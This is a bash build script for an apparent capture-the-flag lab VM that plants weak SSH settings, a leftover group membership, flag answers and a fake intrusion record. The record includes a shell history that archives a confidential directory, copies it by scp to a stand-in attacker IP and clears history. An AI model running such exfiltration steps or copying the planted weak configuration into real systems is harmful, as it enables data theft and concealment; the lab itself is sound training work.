#!/usr/bin/env bash
# =============================================================================
#  Technocrats Inc. CTF Lab - Target Build Script
#  Turns a fresh Ubuntu Server VM into the CTF-Target machine.
#
#  !! SPOILER WARNING !!  This script contains every flag and the full
#  solution path. Players should not read it before playing.
#
#  !! LAB USE ONLY !!  This deliberately creates weak, vulnerable
#  configurations. Run it ONLY on an isolated VM on a host-only network.
#  Never run it on a real or internet-facing machine.
#
#  Usage (on the fresh Ubuntu Server VM):
#     sudo bash setup_target.sh
#  Optional: put IMG_4471.png (the bonus flag photo) in ../player/ first.
# =============================================================================
set -euo pipefail

if [[ $EUID -ne 0 ]]; then
  echo "Run this script with sudo: sudo bash setup_target.sh" >&2
  exit 1
fi

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

# --- Lab configuration (fictional, lab-only credentials) ---------------------
CTF_HOSTNAME="technocrats-inc"
INTERN_USER="jmiller"            # Jordan Miller, the intern
INTERN_PASS='Techno2026!'        # matches .backup/my_logins.txt on the drive
SENIOR_USER="dsmith"             # Dave Smith, senior employee
SENIOR_PASS='Qr7#vLm2!Tz9pWx4'
MGMT_GROUP="management"
MGMT_DIR="/srv/management"
ATTACKER_IP="203.0.113.45"       # TEST-NET-3 documentation range (not a real host)

FLAG2='T3CHNO{cr3ds_f0und_th31r_w4y_h0m3}'
FLAG3='T3CHNO{t3mp0r4ry_4cc3ss_1s_f0r3v3r}'
# Flag 4 answer = attacker IP:  T3CHNO{203.0.113.45}
# Flag 5 answer = cat's name:   T3CHNO{Mochi}

log() { printf '\n[+] %s\n' "$*"; }

# --- 1. Hostname and SSH -----------------------------------------------------
log "Setting hostname to ${CTF_HOSTNAME}"
hostnamectl set-hostname "${CTF_HOSTNAME}"
if ! grep -q "${CTF_HOSTNAME}" /etc/hosts; then
  echo "127.0.1.1 ${CTF_HOSTNAME}" >> /etc/hosts
fi

log "Installing and configuring OpenSSH (password login enabled for the lab)"
apt-get update -qq
DEBIAN_FRONTEND=noninteractive apt-get install -y -qq openssh-server
mkdir -p /etc/ssh/sshd_config.d
cat > /etc/ssh/sshd_config.d/10-ctf-lab.conf <<'EOF'
# CTF lab: allow password logins so the intern's leaked credentials work
PasswordAuthentication yes
KbdInteractiveAuthentication yes
PermitRootLogin no
EOF
systemctl enable ssh >/dev/null 2>&1 || true
systemctl restart ssh

# --- 2. Users and group ------------------------------------------------------
log "Creating users ${SENIOR_USER} and ${INTERN_USER}"
for u in "${SENIOR_USER}" "${INTERN_USER}"; do
  id "$u" &>/dev/null || useradd -m -s /bin/bash "$u"
done
usermod -c "Dave Smith" "${SENIOR_USER}"
usermod -c "Jordan Miller (Intern)" "${INTERN_USER}"
echo "${SENIOR_USER}:${SENIOR_PASS}" | chpasswd
echo "${INTERN_USER}:${INTERN_PASS}" | chpasswd

log "Creating group ${MGMT_GROUP} (the least-privilege mistake)"
getent group "${MGMT_GROUP}" >/dev/null || groupadd "${MGMT_GROUP}"
usermod -aG "${MGMT_GROUP}" "${SENIOR_USER}"
# The vulnerability: Dave added the intern "temporarily" and never removed him.
usermod -aG "${MGMT_GROUP}" "${INTERN_USER}"

# --- 3. Flag 2: intern's home directory --------------------------------------
log "Placing Flag 2 and the Flag 3 hint in /home/${INTERN_USER}"
INTERN_HOME="/home/${INTERN_USER}"
echo "${FLAG2}" > "${INTERN_HOME}/flag2.txt"

cat > "${INTERN_HOME}/notes.txt" <<'EOF'
Week 6 notes - Jordan

- Dave added me to the "management" group so I could pull numbers
  for the Q3 report. He said it was just temporary.
- Report is done!! Need to remind Dave to take me back out of that group.
  (Never did... oops)
- Management share lives under /srv. Don't touch anything in there
  you don't need.
- Buy cat food on the way home!!
EOF

chown "${INTERN_USER}:${INTERN_USER}" "${INTERN_HOME}/flag2.txt" "${INTERN_HOME}/notes.txt"
chmod 640 "${INTERN_HOME}/flag2.txt" "${INTERN_HOME}/notes.txt"

# --- 4. Flag 3: the confidential management share ----------------------------
log "Building ${MGMT_DIR} (Flag 3 + Flag 4 evidence)"
mkdir -p "${MGMT_DIR}/incident_review"
echo "${FLAG3}" > "${MGMT_DIR}/flag3.txt"

cat > "${MGMT_DIR}/IT_memo.txt" <<'EOF'
TECHNOCRATS INC. - INTERNAL IT MEMO
CONFIDENTIAL - MANAGEMENT ONLY

Subject: Suspicious activity on the intern account

Our monitoring flagged an after-hours login to the jmiller account.
Jordan says they were asleep at the time and that they recently lost a
USB drive. We exported the relevant authentication log and the
account's shell history for review:

    /srv/management/incident_review/

Action item for management: identify the source IP of the unauthorized
login so it can be blocked and reported.

- IT Department
EOF

# Authentication log export: normal activity + the intruder's 2:44 AM login
cat > "${MGMT_DIR}/incident_review/auth_export.log" <<EOF
Nov 12 08:58:03 ${CTF_HOSTNAME} sshd[1402]: Accepted password for dsmith from 192.168.56.20 port 50311 ssh2
Nov 12 08:58:03 ${CTF_HOSTNAME} sshd[1402]: pam_unix(sshd:session): session opened for user dsmith(uid=1001) by (uid=0)
Nov 12 09:15:47 ${CTF_HOSTNAME} sshd[1460]: Accepted password for jmiller from 192.168.56.31 port 49820 ssh2
Nov 12 09:15:47 ${CTF_HOSTNAME} sshd[1460]: pam_unix(sshd:session): session opened for user jmiller(uid=1002) by (uid=0)
Nov 12 12:02:11 ${CTF_HOSTNAME} sshd[1702]: Failed password for dsmith from 192.168.56.20 port 50544 ssh2
Nov 12 12:02:19 ${CTF_HOSTNAME} sshd[1702]: Accepted password for dsmith from 192.168.56.20 port 50544 ssh2
Nov 12 17:31:05 ${CTF_HOSTNAME} sshd[1460]: pam_unix(sshd:session): session closed for user jmiller
Nov 12 17:45:52 ${CTF_HOSTNAME} sshd[1402]: pam_unix(sshd:session): session closed for user dsmith
Nov 13 02:41:09 ${CTF_HOSTNAME} sshd[2190]: Invalid user admin from 198.51.100.77 port 40112
Nov 13 02:41:12 ${CTF_HOSTNAME} sshd[2190]: Failed password for invalid user admin from 198.51.100.77 port 40112 ssh2
Nov 13 02:44:17 ${CTF_HOSTNAME} sshd[2211]: Accepted password for jmiller from ${ATTACKER_IP} port 51122 ssh2
Nov 13 02:44:17 ${CTF_HOSTNAME} sshd[2211]: pam_unix(sshd:session): session opened for user jmiller(uid=1002) by (uid=0)
Nov 13 03:06:40 ${CTF_HOSTNAME} sshd[2211]: pam_unix(sshd:session): session closed for user jmiller
Nov 13 09:02:26 ${CTF_HOSTNAME} sshd[2480]: Accepted password for dsmith from 192.168.56.20 port 50902 ssh2
Nov 13 09:20:03 ${CTF_HOSTNAME} sshd[2515]: Accepted password for jmiller from 192.168.56.31 port 50017 ssh2
EOF

# Shell history export: what the intruder did during that session
cat > "${MGMT_DIR}/incident_review/jmiller_history_export.txt" <<'EOF'
# Exported shell history for user jmiller - session of Nov 13, 02:44-03:06
whoami
id
ls -la
cat notes.txt
cat flag2.txt
ls -la /srv
ls -la /srv/management
cat /srv/management/flag3.txt
tar czf /tmp/.m.tgz /srv/management
scp /tmp/.m.tgz drop@203.0.113.45:/loot/
rm -f /tmp/.m.tgz
history -c
exit
EOF

chown -R "${SENIOR_USER}:${MGMT_GROUP}" "${MGMT_DIR}"
chmod 750 "${MGMT_DIR}" "${MGMT_DIR}/incident_review"
chmod 640 "${MGMT_DIR}"/*.txt "${MGMT_DIR}"/incident_review/*

# --- 5. Bonus Flag 5: the cat photo ------------------------------------------
log "Setting up bonus Flag 5 (cat photo)"
mkdir -p "${INTERN_HOME}/Pictures"
PHOTO_SRC="${SCRIPT_DIR}/../player/IMG_4471.png"
if [[ -f "${PHOTO_SRC}" ]]; then
  cp "${PHOTO_SRC}" "${INTERN_HOME}/Pictures/IMG_4471.png"
  chmod 640 "${INTERN_HOME}/Pictures/IMG_4471.png"
  echo "    Copied IMG_4471.png into ${INTERN_HOME}/Pictures/"
else
  echo "    NOTE: ${PHOTO_SRC} not found. Copy the cat photo to"
  echo "    ${INTERN_HOME}/Pictures/IMG_4471.png manually for the bonus flag."
fi
chown -R "${INTERN_USER}:${INTERN_USER}" "${INTERN_HOME}/Pictures"

# --- Done --------------------------------------------------------------------
IP_ADDR="$(hostname -I 2>/dev/null | awk '{print $1}')"
cat <<EOF

============================================================
 Technocrats Inc. target is ready.
   Hostname : ${CTF_HOSTNAME}
   IP       : ${IP_ADDR:-unknown}  (expected 192.168.56.x on host-only)
   SSH      : port 22, password auth enabled

 Next steps:
   1. Confirm Kali can reach this IP on the host-only network.
   2. Shut down and take a VirtualBox snapshot named "CTF-Ready".
      Restoring that snapshot is the reset procedure.
============================================================
EOF
